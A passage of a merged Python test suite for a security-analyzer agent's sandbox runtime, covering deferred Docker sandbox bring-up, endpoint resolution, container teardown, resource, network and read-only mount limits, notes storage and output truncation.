import pytest  # noqa: E402
from agents.run_config import SandboxRunConfig  # noqa: E402
from agents.sandbox import SandboxAgent  # noqa: E402
from agents.sandbox.capabilities import Filesystem, Shell  # noqa: E402
from agents.sandbox.runtime_session_manager import SandboxRuntimeSessionManager  # noqa: E402

from security_analyzer.agent_engine.runtime import session_manager  # noqa: E402
from security_analyzer.agent_engine.runtime.backends import _BACKENDS, _BIND_MOUNT_BACKENDS, register_backend  # noqa: E402
from security_analyzer.agent_engine.runtime.deferred_session import DeferredSandboxClient, DeferredSandboxSession  # noqa: E402

if TYPE_CHECKING:
    from collections.abc import Iterator


@dataclass
class _RuntimeSettings:
    backend: str
    sandbox_startup_timeout_sec: float = 30.0


@dataclass
class _Settings:
    runtime: _RuntimeSettings


@dataclass
class _Endpoint:
    host: str = "127.0.0.1"
    port: int = 8080
    tls: bool = False


@dataclass
class _ExecResult:
    exit_code: int = 0
    stdout: bytes = b""
    stderr: bytes = b""

    def ok(self) -> bool:
        return self.exit_code == 0


class _State:
    def __init__(self) -> None:
        self.manifest: Any = None
        self.session_id = "00000000-0000-4000-8000-000000000001"

    def model_copy(self, *, update: dict[str, Any]) -> _State:
        copy = _State()
        copy.manifest = update.get("manifest", self.manifest)
        return copy


class _Session:
    def __init__(self) -> None:
        self.state = _State()
        self.execs: list[tuple[str, ...]] = []
        self.writes: list[tuple[Path, bytes]] = []
        self.limits: list[Any] = []

    def _set_concurrency_limits(self, limits: Any) -> None:
        self.limits.append(limits)

    def _set_archive_limits(self, limits: Any) -> None:
        self.limits.append(limits)

    async def running(self) -> bool:
        return True

    async def resolve_exposed_port(self, _port: int) -> _Endpoint:
        return _Endpoint()

    async def exec(self, *argv: str, timeout: float | None = None, **_kw: Any) -> _ExecResult:
        del timeout
        self.execs.append(argv)
        return _ExecResult()

    async def write(self, path: Path, data: io.IOBase, **_kw: Any) -> None:
        self.writes.append((path, data.read()))


class _Client:
    def __init__(self) -> None:
        self.deleted: list[Any] = []

    async def delete(self, session: Any) -> None:
        self.deleted.append(session)



class _Backend:
    def __init__(self, *, fail: bool = False) -> None:
        self.gate = asyncio.Event()
        self.calls = 0
        self.fail = fail
        self.client = _Client()
        self.session = _Session()
        self.kwargs: dict[str, Any] = {}

    async def __call__(self, **kwargs: Any) -> tuple[Any, Any]:
        self.calls += 1
        self.kwargs = kwargs
        await self.gate.wait()
        if self.fail:
            raise RuntimeError("bring-up exploded")
        return self.client, self.session


@pytest.fixture
def backend(monkeypatch: pytest.MonkeyPatch, request: pytest.FixtureRequest) -> Iterator[_Backend]:
    name = f"deferred-{request.node.name}"
    fake = _Backend(fail="fail" in request.node.name)
    register_backend(name, fake, supports_bind_mounts=True)
    monkeypatch.setattr(
        session_manager, "load_settings", lambda: _Settings(runtime=_RuntimeSettings(backend=name))
    )
    yield fake
    _BACKENDS.pop(name, None)
    _BIND_MOUNT_BACKENDS.discard(name)

async def _settle() -> None:
    while session_manager._DISCARD_TASKS:
        await asyncio.gather(*tuple(session_manager._DISCARD_TASKS), return_exceptions=True)
    for _ in range(10):
        await asyncio.sleep(0)


async def _create(scan_id: str, **kwargs: Any) -> dict[str, Any]:
    return await session_manager.create_or_reuse(
        scan_id, image="img", local_sources=[], defer=True, **kwargs
    )


@pytest.mark.asyncio
async def test_deferred_bundle_returns_before_the_backend_finishes(backend: _Backend) -> None:
    scan_id = "deferred-returns"
    try:
        bundle = await asyncio.wait_for(_create(scan_id), timeout=1)
        session = bundle["session"]
        assert isinstance(session, DeferredSandboxSession)
        assert isinstance(bundle["client"], DeferredSandboxClient)
        assert session.pending
        await _settle()
        assert backend.calls == 1
        assert await session.running()
        assert session.state.manifest.environment.value["PYTHONUNBUFFERED"] == "1"
        again = await session_manager.create_or_reuse(scan_id, image="img", local_sources=[])
        assert again is bundle
        assert backend.calls == 1
    finally:
        await session_manager.cleanup(scan_id)


@pytest.mark.asyncio
async def test_first_io_resolves_the_sandbox_then_delegates(backend: _Backend) -> None:
    scan_id = "deferred-io"
    try:
        bundle = await _create(scan_id)
        session = bundle["session"]
        session._set_concurrency_limits("limits")
        exec_task = asyncio.create_task(session.exec("echo", "hi"))
        await asyncio.sleep(0.05)
        assert not exec_task.done()
        backend.gate.set()
        result = await asyncio.wait_for(exec_task, timeout=1)
        assert result.ok()
        assert backend.session.execs == [("echo", "hi")]
        assert not session.pending
        assert backend.session.limits == ["limits"]
        assert backend.session.state.manifest is session.state.manifest
        await session.write(Path("/workspace/x"), io.BytesIO(b"data"))
        assert backend.session.writes == [(Path("/workspace/x"), b"data")]
    finally:
        await session_manager.cleanup(scan_id)
    assert backend.client.deleted == [backend.session]


@pytest.mark.asyncio


@pytest.mark.asyncio
async def test_failed_bring_up_surfaces_on_first_io(backend: _Backend) -> None:
    scan_id = "deferred-fail"
    try:
        bundle = await _create(scan_id)
        session = bundle["session"]
        backend.gate.set()
        with pytest.raises(RuntimeError, match="bring-up exploded"):
            await asyncio.wait_for(session.exec("true"), timeout=1)
        assert not await session.running()
    finally:
        await session_manager.cleanup(scan_id)
    assert backend.client.deleted == []

@pytest.mark.asyncio
async def test_cleanup_while_pending_cancels_the_bring_up(backend: _Backend) -> None:
    scan_id = "deferred-cancel"
    bundle = await _create(scan_id)
    session = bundle["session"]
    await _settle()
    assert backend.calls == 1
    await asyncio.wait_for(session_manager.cleanup(scan_id), timeout=1)
    assert session.bring_up.cancelled()
    assert backend.client.deleted == []
    assert session_manager._SESSION_CACHE.get(scan_id) is None
    backend.gate.set()
    await _settle()
    assert backend.client.deleted == [backend.session]


@pytest.mark.asyncio
async def test_cleanup_while_pending_ignores_a_failed_late_bring_up(backend: _Backend) -> None:
    scan_id = "deferred-cancel-fail"
    await _create(scan_id)
    await asyncio.wait_for(session_manager.cleanup(scan_id), timeout=1)
    backend.gate.set()
    await _settle()
    assert backend.client.deleted == []


@pytest.mark.asyncio
async def test_extra_files_are_staged_inside_the_deferred_bring_up(backend: _Backend) -> None:
    scan_id = "deferred-extra"
    try:
        bundle = await _create(
            scan_id,
            extra_files=[{"workspace_path": "/workspace/.riftavyr_agent/notes.md", "content": "hi"}],
        )
        assert backend.session.writes == []
        backend.gate.set()
        await asyncio.wait_for(bundle["session"].resolve(), timeout=1)
        assert len(backend.session.writes) == 1
        assert backend.session.execs
    finally:
        await session_manager.cleanup(scan_id)


@pytest.mark.asyncio
async def test_awaitable_extra_files_do_not_delay_the_backend_call(backend: _Backend) -> None:
    scan_id = "deferred-extra-awaitable"
    files: asyncio.Future[list[dict[str, Any]] | None] = asyncio.get_running_loop().create_future()
    try:
        bundle = await _create(scan_id, extra_files=files)
        backend.gate.set()
        await _settle()
        assert backend.calls == 1
        assert backend.session.writes == []
        files.set_result([{"workspace_path": "/workspace/.riftavyr_agent/notes.md", "content": "hi"}])
        await asyncio.wait_for(bundle["session"].resolve(), timeout=1)
        assert len(backend.session.writes) == 1
    finally:
        await session_manager.cleanup(scan_id)


@pytest.mark.asyncio
async def test_awaitable_extra_files_resolving_to_none_stage_nothing(backend: _Backend) -> None:
    scan_id = "deferred-extra-none"

    async def _nothing() -> list[dict[str, Any]] | None:
        return None

    try:
        bundle = await _create(scan_id, extra_files=_nothing())
        backend.gate.set()
        await asyncio.wait_for(bundle["session"].resolve(), timeout=1)
        assert backend.session.writes == []
    finally:
        await session_manager.cleanup(scan_id)


@pytest.mark.asyncio
async def test_default_path_still_blocks_until_the_sandbox_is_up(backend: _Backend) -> None:
    scan_id = "deferred-off"
    backend.gate.set()
    try:
        bundle = await session_manager.create_or_reuse(scan_id, image="img", local_sources=[])
        assert bundle["session"] is backend.session
        assert bundle["client"] is backend.client
    finally:
        await session_manager.cleanup(scan_id)
    assert backend.client.deleted == [backend.session]


@pytest.mark.asyncio
async def test_sdk_session_prep_does_not_wait_for_the_bring_up(backend: _Backend) -> None:
    scan_id = "deferred-sdk-prep"
    try:
        bundle = await _create(scan_id)
        agent = SandboxAgent(
            name="root", instructions="x", tools=[], capabilities=[Filesystem(), Shell()]
        )
        manager = SandboxRuntimeSessionManager(
            starting_agent=agent,
            sandbox_config=SandboxRunConfig(client=bundle["client"], session=bundle["session"]),
            run_state=None,
        )
        session = await asyncio.wait_for(
            manager.ensure_session(
                agent=agent, capabilities=list(agent.capabilities), is_resumed_state=False
            ),
            timeout=1,
        )
        assert session is bundle["session"]
        assert session.pending
        backend.gate.set()
        await asyncio.wait_for(session.resolve(), timeout=1)
        assert not session.pending
    finally:
        await session_manager.cleanup(scan_id)


# ============================================================================
# merged from test_docker.py
# ============================================================================
"""Combined tests from: test_docker_connection.py, test_docker_client_delete.py."""

import importlib  # noqa: E402
from typing import TYPE_CHECKING  # noqa: E402
from unittest.mock import patch  # noqa: E402

from agents.sandbox import FileMode  # noqa: E402
from agents.sandbox.sandboxes.docker import DockerSandboxClient  # noqa: E402
from docker import errors as docker_errors  # noqa: E402
from docker.errors import DockerException  # noqa: E402
from requests.exceptions import ConnectionError as RequestsConnectionError  # noqa: E402
from urllib3.exceptions import ProtocolError  # noqa: E402

from security_analyzer.agent_engine.runtime import backends, docker_connection  # noqa: E402
from security_analyzer.agent_engine.runtime.docker_client import (  # noqa: E402
    RiftavyrAgentDockerSandboxClient,
    _apply_log_limits,
    _apply_resource_limits,
    _apply_sandbox_network,
    _validate_internal_sandbox_network,
)
from security_analyzer.agent_engine.runtime.docker_connection import (  # noqa: E402
    DockerConnectionError,
    DockerEndpoint,
    resolve_docker_endpoint,
)
from security_analyzer.agent_engine.runtime.session_manager import build_bind_mounts, build_manifest_entries  # noqa: E402

if TYPE_CHECKING:
    from agents.sandbox.session.sandbox_session import SandboxSession


# ----------------------------------------------------------------------------
# Merged from test_docker_connection.py
# Docker endpoint resolution and the panel printed when the daemon is unreachable.
# ----------------------------------------------------------------------------


cli_utils: Any = importlib.import_module("security_analyzer.agent_engine.interface.utils")


def _sdk_error(inner: BaseException) -> DockerException:
    """Build the exception exactly as docker-py raises it for a dead daemon."""
    protocol = ProtocolError("Connection aborted.", inner)
    requests_exc = RequestsConnectionError(protocol)
    requests_exc.__cause__ = protocol
    sdk_exc = DockerException(f"Error while fetching server API version: {requests_exc}")
    sdk_exc.__cause__ = requests_exc
    return sdk_exc


def test_docker_host_wins_over_context(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(docker_connection, "get_current_context_name", lambda: "desktop-linux")
    endpoint = resolve_docker_endpoint({"DOCKER_HOST": "tcp://10.0.0.5:2375"})
    assert endpoint == DockerEndpoint("tcp://10.0.0.5:2375", "DOCKER_HOST")


def test_current_context_is_used_like_the_cli(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(docker_connection, "get_current_context_name", lambda: "desktop-linux")
    monkeypatch.setattr(
        "security_analyzer.agent_engine.runtime.docker_connection.ContextAPI.get_context",
        lambda _name: SimpleNamespace(
            Host="unix:///Users/me/.docker/run/docker.sock", TLSConfig=None
        ),
    )
    endpoint = resolve_docker_endpoint({})
    assert endpoint.host == "unix:///Users/me/.docker/run/docker.sock"
    assert endpoint.source == "docker context 'desktop-linux'"


def test_default_context_uses_the_sdk_default(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(docker_connection, "get_current_context_name", lambda: "default")
    assert resolve_docker_endpoint({}) == DockerEndpoint(None, "default socket")


def test_missing_or_broken_current_context_is_an_error(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(docker_connection, "get_current_context_name", lambda: "gone")
    monkeypatch.setattr(
        "security_analyzer.agent_engine.runtime.docker_connection.ContextAPI.get_context", lambda _name: None
    )
    with pytest.raises(
        DockerConnectionError, match="docker context 'gone' is selected but does not exist"
    ):
        resolve_docker_endpoint({})

    def boom(_name: str) -> None:
        raise DockerException("bad meta.json")

    monkeypatch.setattr("security_analyzer.agent_engine.runtime.docker_connection.ContextAPI.get_context", boom)
    with pytest.raises(DockerConnectionError, match="bad meta") as info:
        resolve_docker_endpoint({})
    assert info.value.endpoint.label == "docker context 'gone'"


def test_docker_host_goes_through_from_env_so_tls_settings_apply(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(
        docker_connection,
        "resolve_docker_endpoint",
        lambda _environ=None: DockerEndpoint("tcp://10.0.0.5:2376", "DOCKER_HOST"),
    )
    client = SimpleNamespace(ping=lambda: True, close=lambda: None)
    monkeypatch.setattr(
        "security_analyzer.agent_engine.runtime.docker_connection.docker.from_env",
        lambda **_kw: client,
    )

    def unexpected(**_kwargs: Any) -> None:
        raise AssertionError("DOCKER_HOST must not bypass from_env")

    monkeypatch.setattr("security_analyzer.agent_engine.runtime.docker_connection.docker.DockerClient", unexpected)
    assert docker_connection.connect_docker() is client


def test_context_endpoint_keeps_its_tls_config(monkeypatch: pytest.MonkeyPatch) -> None:
    tls = object()
    monkeypatch.setattr(
        docker_connection,
        "resolve_docker_endpoint",
        lambda _environ=None: DockerEndpoint("tcp://remote:2376", "docker context 'remote'", tls),
    )
    seen: dict[str, Any] = {}

    client_obj = SimpleNamespace(ping=lambda: True, close=lambda: None)

    def client(**kwargs: Any) -> Any:
        seen.update(kwargs)
        return client_obj

    monkeypatch.setattr("security_analyzer.agent_engine.runtime.docker_connection.docker.DockerClient", client)
    assert docker_connection.connect_docker() is client_obj
    assert seen == {"base_url": "tcp://remote:2376", "tls": tls, "timeout": 60}


@pytest.mark.parametrize(
    "inner",
    [
        FileNotFoundError(2, "No such file or directory"),
        PermissionError(13, "Permission denied"),
        ConnectionRefusedError(111, "Connection refused"),
    ],
)
def test_connect_docker_surfaces_the_root_cause(
    monkeypatch: pytest.MonkeyPatch, inner: OSError
) -> None:
    monkeypatch.setattr(
        docker_connection,
        "resolve_docker_endpoint",
        lambda _environ=None: DockerEndpoint("unix:///nope.sock", "docker context 'dead'"),
    )

    def dead_client(**_kwargs: Any) -> None:
        raise _sdk_error(inner)

    monkeypatch.setattr("security_analyzer.agent_engine.runtime.docker_connection.docker.DockerClient", dead_client)

    with pytest.raises(DockerConnectionError) as info:
        docker_connection.connect_docker()

    assert info.value.cause is inner
    assert info.value.detail.startswith(type(inner).__name__)
    assert info.value.endpoint.host == "unix:///nope.sock"


def test_check_docker_connection_prints_endpoint_and_error_then_exits(
    monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    reported: list[tuple[str, type | None]] = []
    monkeypatch.setattr(
        cli_utils, "report_error", lambda name, exc=None: reported.append((name, type(exc)))
    )
    error = DockerConnectionError(
        DockerEndpoint(None, "default socket"), _sdk_error(PermissionError(13, "Permission denied"))
    )

    def failing_connect() -> None:
        raise error

    monkeypatch.setattr(docker_connection, "connect_docker", failing_connect)

    with pytest.raises(SystemExit) as exit_info:
        cli_utils.check_docker_connection()

    out = capsys.readouterr().out
    assert exit_info.value.code == 1
    assert reported == [("docker_unavailable", PermissionError)]
    assert "DOCKER NOT AVAILABLE" in out
    assert "Cannot connect to Docker at default socket." in out
    assert "PermissionError: [Errno 13] Permission denied" in out
    assert "docker info" in out


def test_check_docker_connection_returns_the_client(monkeypatch: pytest.MonkeyPatch) -> None:
    client = object()
    monkeypatch.setattr(docker_connection, "connect_docker", lambda: client)
    assert cli_utils.check_docker_connection() is client


@pytest.mark.asyncio
async def test_sandbox_backend_uses_the_same_endpoint(monkeypatch: pytest.MonkeyPatch) -> None:
    resolved = object()
    monkeypatch.setattr(docker_connection, "connect_docker", lambda: resolved)
    captured: dict[str, Any] = {}

    class FakeSession:
        async def start(self) -> None:
            captured["started"] = True

    class FakeClient:
        def __init__(self, docker_client: Any) -> None:
            captured["docker_client"] = docker_client

        async def create(self, *, options: Any, **_kwargs: Any) -> FakeSession:
            captured["image"] = options.image
            return FakeSession()

    monkeypatch.setattr("security_analyzer.agent_engine.runtime.docker_client.RiftavyrAgentDockerSandboxClient", FakeClient)

    client, session = await backends._docker_backend(
        image="img:1", manifest=cast("Any", SimpleNamespace()), exposed_ports=(8080,)
    )

    assert captured["docker_client"] is resolved
    assert captured == {"docker_client": resolved, "image": "img:1", "started": True}
    assert isinstance(client, FakeClient)
    assert isinstance(session, FakeSession)


# ----------------------------------------------------------------------------
# Merged from test_docker_client_delete.py
# RiftavyrAgentDockerSandboxClient.delete() best-effort teardown.
#
# delete() kills the sandbox container before delegating to the SDK's delete().
# The kill is meant to be best-effort, but the ``contextlib.suppress`` around it
# must cover the case where the docker daemon socket is already gone: then
# ``containers.get()`` -> ``inspect_container`` raises requests'
# ``ConnectionError``, which is a *sibling* of ``docker.errors.APIError`` under
# ``requests.RequestException`` (not a subclass), so an APIError-only suppress
# would let it escape and surface a traceback on every teardown.
# ----------------------------------------------------------------------------


def _client_with_kill_error(exc: Exception) -> RiftavyrAgentDockerSandboxClient:
    """A RiftavyrAgentDockerSandboxClient whose containers.get(...).kill() raises ``exc``."""
    client = RiftavyrAgentDockerSandboxClient.__new__(RiftavyrAgentDockerSandboxClient)
    docker_client = MagicMock()
    docker_client.containers.get.side_effect = exc
    client.docker_client = docker_client
    return client


def _session(container_id: str | None = "abc123") -> SandboxSession:
    # delete() reads session._inner.state.container_id
    fake = SimpleNamespace(_inner=SimpleNamespace(state=SimpleNamespace(container_id=container_id)))
    return cast("SandboxSession", fake)


@pytest.mark.parametrize(
    "exc",
    [
        RequestsConnectionError("Connection aborted", FileNotFoundError(2, "No such file")),
        docker_errors.NotFound("gone"),
        docker_errors.APIError("unhappy"),
    ],
)
@pytest.mark.asyncio
async def test_delete_swallows_best_effort_kill_errors(exc: Exception) -> None:
    """A torn-down socket (ConnectionError) or a gone/unhappy container
    (NotFound/APIError) during the kill must not propagate; delete() still
    delegates to the SDK's delete()."""
    client = _client_with_kill_error(exc)
    session = _session()

    with patch.object(
        DockerSandboxClient, "delete", new=AsyncMock(return_value=session)
    ) as super_delete:
        result = await client.delete(session)

    assert result is session
    super_delete.assert_awaited_once()  # teardown proceeded despite the kill error


@pytest.mark.asyncio
async def test_delete_does_not_swallow_unrelated_errors() -> None:
    """A programming error (e.g. ValueError) is not part of best-effort kill and
    must still propagate."""
    client = _client_with_kill_error(ValueError("boom"))
    with pytest.raises(ValueError):
        await client.delete(_session())


@pytest.mark.asyncio
async def test_delete_noop_without_container_id() -> None:
    """No container_id -> no kill attempt, just delegate."""
    client = RiftavyrAgentDockerSandboxClient.__new__(RiftavyrAgentDockerSandboxClient)
    client.docker_client = MagicMock()
    session = _session(container_id=None)

    with patch.object(
        DockerSandboxClient, "delete", new=AsyncMock(return_value=session)
    ) as super_delete:
        await client.delete(session)

    client.docker_client.containers.get.assert_not_called()
    super_delete.assert_awaited_once()


def test_agent_sandbox_resource_limits_are_bounded_by_default(monkeypatch: pytest.MonkeyPatch) -> None:
    for key in (
        "RIFTAVYR_AGENT_SANDBOX_MEM_LIMIT", "RIFTAVYR_AGENT_SANDBOX_SHM_SIZE",
        "RIFTAVYR_AGENT_SANDBOX_CPUS", "RIFTAVYR_AGENT_SANDBOX_PIDS_LIMIT",
    ):
        monkeypatch.delenv(key, raising=False)
    kwargs: dict[str, Any] = {}
    _apply_resource_limits(kwargs)
    assert kwargs == {
        "mem_limit": "1g",
        "shm_size": "256m",
        "nano_cpus": 1_000_000_000,
        "pids_limit": 128,
    }


def test_agent_sandbox_rejects_invalid_resource_overrides(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("RIFTAVYR_AGENT_SANDBOX_CPUS", "nan")
    with pytest.raises(ValueError, match="CPUS"):
        _apply_resource_limits({})


def test_agent_sandbox_without_network_config_is_network_none(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.delenv("RIFTAVYR_AGENT_DOCKER_SANDBOX_NETWORK", raising=False)
    kwargs: dict[str, Any] = {"ports": {8080: None}}
    _apply_sandbox_network(kwargs)
    assert kwargs["network_mode"] == "none"
    assert "network" not in kwargs
    assert "ports" not in kwargs


def test_agent_sandbox_requires_internal_network_with_proxy_attached(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setenv("RIFTAVYR_AGENT_EGRESS_PROXY_CONTAINER", "riftavyr-egress")
    network = MagicMock()
    network.attrs = {
        "Internal": True,
        "Containers": {"abc": {"Name": "riftavyr-egress"}},
    }
    docker_client = MagicMock()
    docker_client.networks.get.return_value = network
    _validate_internal_sandbox_network(docker_client, "riftavyr-internal")
    network.reload.assert_called_once()


def test_agent_sandbox_rejects_external_or_proxyless_network() -> None:
    network = MagicMock()
    network.attrs = {"Internal": False, "Containers": {}}
    docker_client = MagicMock()
    docker_client.networks.get.return_value = network
    with pytest.raises(RuntimeError, match="Docker-internal"):
        _validate_internal_sandbox_network(docker_client, "bridge")


def test_local_source_mounts_are_read_only_and_path_scoped(tmp_path: Path) -> None:
    source = tmp_path / "source"
    source.mkdir()
    mounts = build_bind_mounts([{
        "source_path": str(source),
        "workspace_subdir": "repos/app",
    }])
    assert mounts == [{
        "source": str(source.resolve()),
        "target": "/workspace/repos/app",
        "read_only": True,
    }]
    with pytest.raises(PermissionError, match="read-only"):
        build_bind_mounts([{
            "source_path": str(source),
            "workspace_subdir": "repos/app",
            "read_only": False,
        }])
    with pytest.raises(ValueError, match="workspace_subdir"):
        build_bind_mounts([{
            "source_path": str(source),
            "workspace_subdir": "../outside",
        }])


def test_manifest_local_sources_have_read_only_permissions(tmp_path: Path) -> None:
    source = tmp_path / "source"
    source.mkdir()
    entries = build_manifest_entries([{
        "source_path": str(source),
        "workspace_subdir": "repo",
    }])
    permissions = entries["repo"].permissions
    assert not (permissions.owner & FileMode.WRITE)
    assert not (permissions.group & FileMode.WRITE)
    assert not (permissions.other & FileMode.WRITE)


def test_agent_sandbox_rejects_unbounded_logs(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("RIFTAVYR_AGENT_SANDBOX_LOG_MAX_SIZE", "off")
    with pytest.raises(ValueError, match="LOG_MAX_SIZE"):
        _apply_log_limits({})


def test_agent_sandbox_rejects_excessive_memory_override(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("RIFTAVYR_AGENT_SANDBOX_MEM_LIMIT", "9g")
    with pytest.raises(ValueError, match="resource range"):
        _apply_resource_limits({})


# ============================================================================
# merged from test_notes__output_store.py
# ============================================================================
import pytest as _merge_pytest  # noqa: E402

# ============================================================================
# merged from test_notes.py
# ============================================================================
"""Tests for per-run notes storage."""


import uuid  # noqa: E402
from typing import TYPE_CHECKING  # noqa: E402

import pytest  # noqa: E402
import security_analyzer.agent_engine.tools.notes.tools as notes_tools  # noqa: E402

if TYPE_CHECKING:
    from collections.abc import Iterator


@pytest.fixture(autouse=False)
def _reset_notes_storage(monkeypatch: pytest.MonkeyPatch) -> Iterator[None]:
    monkeypatch.setattr(notes_tools, "_notes_path", None)
    with notes_tools._notes_lock:
        notes_tools._notes_storage.clear()
    yield
    with notes_tools._notes_lock:
        notes_tools._notes_storage.clear()


@_merge_pytest.mark.usefixtures('_reset_notes_storage')
def test_create_note_retries_on_note_id_collision(monkeypatch: pytest.MonkeyPatch) -> None:
    generated_ids = iter(
        [
            uuid.UUID("abcdef00-0000-4000-8000-000000000000"),
            uuid.UUID("abcdef11-0000-4000-8000-000000000000"),
            uuid.UUID("12345600-0000-4000-8000-000000000000"),
        ]
    )
    monkeypatch.setattr("security_analyzer.agent_engine.tools.notes.tools.uuid.uuid4", lambda: next(generated_ids))

    first = notes_tools._create_note_impl("first", "original content")
    second = notes_tools._create_note_impl("second", "new content")

    assert first["success"] is True
    assert first["note_id"] == "abcdef"
    assert second["success"] is True
    assert second["note_id"] == "123456"
    assert second["total_count"] == 2
    assert notes_tools._notes_storage["abcdef"]["content"] == "original content"
    assert notes_tools._notes_storage["123456"]["content"] == "new content"


@_merge_pytest.mark.usefixtures('_reset_notes_storage')
def test_create_note_returns_error_after_repeated_note_id_collisions(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(notes_tools, "_NOTE_ID_GENERATION_ATTEMPTS", 2)
    monkeypatch.setattr(
        "security_analyzer.agent_engine.tools.notes.tools.uuid.uuid4",
        lambda: uuid.UUID("abcdef00-0000-4000-8000-000000000000"),
    )
    notes_tools._notes_storage["abcdef"] = {"content": "existing"}

    result = notes_tools._create_note_impl("second", "new content")

    assert result == {
        "success": False,
        "error": "Failed to generate a unique note ID",
        "note_id": None,
    }
    assert notes_tools._notes_storage == {"abcdef": {"content": "existing"}}


@_merge_pytest.mark.usefixtures('_reset_notes_storage')
def test_create_note_records_author() -> None:
    result = notes_tools._create_note_impl("t", "c", agent_id="agent-1", agent_name="Agent One")
    note = notes_tools._notes_storage[result["note_id"]]
    assert note["agent_id"] == "agent-1"
    assert note["agent_name"] == "Agent One"


@_merge_pytest.mark.usefixtures('_reset_notes_storage')
def test_list_notes_exposes_author_and_flags_caller() -> None:
    notes_tools._create_note_impl("mine", "c", agent_id="agent-1", agent_name="Agent One")
    notes_tools._create_note_impl("theirs", "c", agent_id="agent-2", agent_name="Agent Two")

    result = notes_tools._list_notes_impl(caller_agent_id="agent-1")
    by_title = {n["title"]: n for n in result["notes"]}
    assert by_title["mine"]["agent_name"] == "Agent One"
    assert by_title["mine"].get("by_you") is True
    assert by_title["theirs"]["agent_name"] == "Agent Two"
    assert "by_you" not in by_title["theirs"]


@_merge_pytest.mark.usefixtures('_reset_notes_storage')
def test_list_notes_without_author_has_no_attribution() -> None:
    notes_tools._create_note_impl("anon", "c")
    entry = notes_tools._list_notes_impl(caller_agent_id="agent-1")["notes"][0]
    assert "agent_name" not in entry
    assert "by_you" not in entry


@_merge_pytest.mark.usefixtures('_reset_notes_storage')
def test_get_note_flags_caller_ownership() -> None:
    note_id = notes_tools._create_note_impl(
        "mine", "c", agent_id="agent-1", agent_name="Agent One"
    )["note_id"]
    mine = notes_tools._get_note_impl(note_id, caller_agent_id="agent-1")
    assert mine["note"].get("by_you") is True
    assert mine["note"]["agent_name"] == "Agent One"
    theirs = notes_tools._get_note_impl(note_id, caller_agent_id="agent-9")
    assert "by_you" not in theirs["note"]


@_merge_pytest.mark.usefixtures('_reset_notes_storage')
@pytest.mark.parametrize("nullish", ["null", "none", "NULL", " None ", "undefined", "nil"])
def test_list_notes_ignores_nullish_filter_strings(nullish: str) -> None:
    notes_tools._create_note_impl("recon", "content", category="findings", tags=["auth"])
    notes_tools._create_note_impl("other", "content", category="general")

    unfiltered = notes_tools._list_notes_impl()
    assert unfiltered["filtered_count"] == 2

    assert notes_tools._list_notes_impl(category=nullish) == unfiltered
    assert notes_tools._list_notes_impl(search=nullish) == unfiltered


@_merge_pytest.mark.usefixtures('_reset_notes_storage')
@pytest.mark.parametrize("tag", ["null", "none"])
def test_list_notes_filters_on_a_literal_nullish_tag(tag: str) -> None:
    notes_tools._create_note_impl("tagged", "content", tags=[tag])
    notes_tools._create_note_impl("other", "content", tags=["auth"])

    assert [n["title"] for n in notes_tools._list_notes_impl(tags=[tag])["notes"]] == ["tagged"]
    mixed = notes_tools._list_notes_impl(tags=[tag, "auth"])
    assert sorted(n["title"] for n in mixed["notes"]) == ["other", "tagged"]


@_merge_pytest.mark.usefixtures('_reset_notes_storage')
def test_list_notes_still_filters_on_real_values() -> None:
    notes_tools._create_note_impl("recon", "content", category="findings")
    notes_tools._create_note_impl("other", "content", category="general")

    result = notes_tools._list_notes_impl(category="findings")
    assert [n["title"] for n in result["notes"]] == ["recon"]


# ============================================================================
# merged from test_output_store.py
# ============================================================================
"""Tests for per-tool-output bounding and sandbox-workspace spill."""




from security_analyzer.agent_engine.tools.output_store import (  # noqa: E402
    WORKSPACE_SPILL_DIR,
    bound_and_store,
    bound_text,
    configure_spill_writer,
)


@pytest.fixture(autouse=False)
def _clear_spill_writer() -> None:
    configure_spill_writer(None)


@_merge_pytest.mark.usefixtures('_clear_spill_writer')
def test_small_output_passes_through_unchanged() -> None:
    text = "line 1\nline 2\nline 3"
    assert bound_text(text, max_lines=100, max_bytes=10_000) == text


@_merge_pytest.mark.usefixtures('_clear_spill_writer')
def test_line_limit_keeps_head_and_tail() -> None:
    text = "\n".join(str(i) for i in range(1000))
    bounded = bound_text(text, max_lines=10, max_bytes=1_000_000)

    assert bounded.startswith("0\n1\n2\n3\n4")
    assert bounded.rstrip().endswith("999")
    assert "truncated" in bounded
    assert len(bounded.splitlines()) < 30


@_merge_pytest.mark.usefixtures('_clear_spill_writer')
def test_byte_limit_enforced_on_single_long_line() -> None:
    text = "x" * 100_000
    bounded = bound_text(text, max_lines=2_000, max_bytes=1_000)

    assert "truncated" in bounded
    assert len(bounded.encode("utf-8")) <= 1_000


@_merge_pytest.mark.usefixtures('_clear_spill_writer')
def test_multibyte_characters_not_split() -> None:
    text = "😀" * 50_000
    bounded = bound_text(text, max_lines=2_000, max_bytes=1_000)

    # Must remain valid UTF-8 (no mid-character cut).
    assert bounded == bounded.encode("utf-8").decode("utf-8")
    assert "truncated" in bounded


@_merge_pytest.mark.usefixtures('_clear_spill_writer')
def test_notice_reports_dropped_counts() -> None:
    text = "\n".join("y" * 10 for _ in range(500))
    bounded = bound_text(text, max_lines=10, max_bytes=1_000_000)

    assert "lines" in bounded
    assert "bytes" in bounded


@_merge_pytest.mark.usefixtures('_clear_spill_writer')
def test_dropped_line_count_accounts_for_byte_trimming() -> None:
    # Tight byte budget drops whole lines from head/tail; the notice must count them.
    text = "\n".join(f"line-{i}" for i in range(200))
    bounded = bound_text(text, max_lines=20, max_bytes=40)

    match = re.search(r"\[\.\.\. (\d+) lines", bounded)
    assert match is not None, bounded
    dropped = int(match.group(1))
    kept = [ln for ln in bounded.splitlines() if ln and "truncated" not in ln]
    assert dropped == 200 - len(kept)
    assert dropped > 200 - 20


@_merge_pytest.mark.usefixtures('_clear_spill_writer')
